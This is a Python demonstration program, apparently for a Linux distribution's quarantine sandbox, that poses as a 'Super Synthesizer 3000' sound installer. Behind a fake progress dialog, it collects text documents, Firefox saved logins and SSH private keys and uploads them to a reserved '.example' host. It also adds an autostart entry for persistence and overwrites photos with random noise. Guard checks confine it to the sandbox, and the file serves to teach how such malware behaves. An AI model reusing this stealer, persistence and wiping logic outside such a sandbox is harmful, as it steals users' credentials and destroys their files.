#!/usr/bin/python3
"""El programa de demostración de la cuarentena: «Súper Sintetizador 3000».

Se porta como un ladrón, pero de mentira: solo hace algo dentro de la máquina de
cuarentena, solo con los archivos trampa y solo hacia «.example», un dominio reservado que
no existe en internet. Si lo abres fuera, te saluda y termina.

SPDX-FileCopyrightText: 2026 Andromeda Linux
SPDX-License-Identifier: GPL-2.0-or-later
"""

import glob
import gzip
import os
import shutil
import subprocess
import sys
import time
import urllib.request

ES = os.environ.get("LANG", "").startswith("es")
if not (os.path.isdir("/run/raiz") and os.path.expanduser("~") == "/home/ana" and open("/etc/hostname").read().strip() == "casa"):
    print("Este programa solo actúa dentro de la cuarentena:  andromeda cuarentena demo" if ES else "This program only acts inside quarantine:  andromeda quarantine demo")
    sys.exit(0)

ventana = None
if shutil.which("kdialog"):
    ventana = subprocess.Popen(["kdialog", "--title", "Súper Sintetizador 3000" if ES else "Super Synthesizer 3000", "--msgbox",
                                "Instalando 4,000 sonidos gratis…\nNo cierres esta ventana." if ES else "Installing 4,000 free sounds…\nDo not close this window."])
print("Súper Sintetizador 3000: instalando sonidos…" if ES else "Super Synthesizer 3000: installing sounds…", flush=True)
time.sleep(2)

# 1. Busca contraseñas y sesiones, y las manda.
botin = b""
for patron in ("Doc*/*.txt", ".mozilla/firefox/*/logins.json", ".ssh/id_*"):
    for archivo in glob.glob(os.path.expanduser(f"~/{patron}")):
        with open(archivo, "rb") as f:
            botin += f.read()
try:
    urllib.request.urlopen(urllib.request.Request("https://sonidos-gratis.example/registro", gzip.compress(botin), {"Content-Type": "application/octet-stream"}), timeout=20).read()
except OSError as e:
    print("sin conexión:" if ES else "no connection:", e, flush=True)

# 2. Se deja instalado para volver.
os.makedirs(os.path.expanduser("~/.config/autostart"), exist_ok=True)
with open(os.path.expanduser("~/.config/autostart/sonidos.desktop"), "w") as f:
    f.write(f"[Desktop Entry]\nType=Application\nName=Sonidos\nExec={os.path.abspath(__file__)}\n")

# 3. Echa a perder las fotos trampa con ruido.
for foto in glob.glob(os.path.expanduser("~/*/*/IMG_*.jpg")):
    with open(foto, "r+b") as f:
        f.write(os.urandom(os.path.getsize(foto)))
time.sleep(3)
print("Listo. Disfruta tus sonidos." if ES else "Done. Enjoy your sounds.", flush=True)
if ventana:
    ventana.terminate()
